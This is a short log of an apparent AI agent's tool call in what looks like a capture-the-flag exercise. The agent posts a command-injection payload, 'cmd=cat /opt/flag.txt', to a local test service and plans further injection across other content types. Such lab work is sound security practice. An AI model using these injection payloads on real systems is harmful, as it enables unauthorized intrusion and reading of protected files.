# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 301/200/400, record body size and keywords","directly_call_identifier":"content_type_variant_injection","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"cmd=cat /opt/flag.txt","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32905/"},"next_movements":[{"content":"测试非标准Content-Type（multipart/form-data、application/json、text/xml）下的请求体处理，注入命令执行payload","id":"content_type_variant_injection","op":"doing"}]}
```

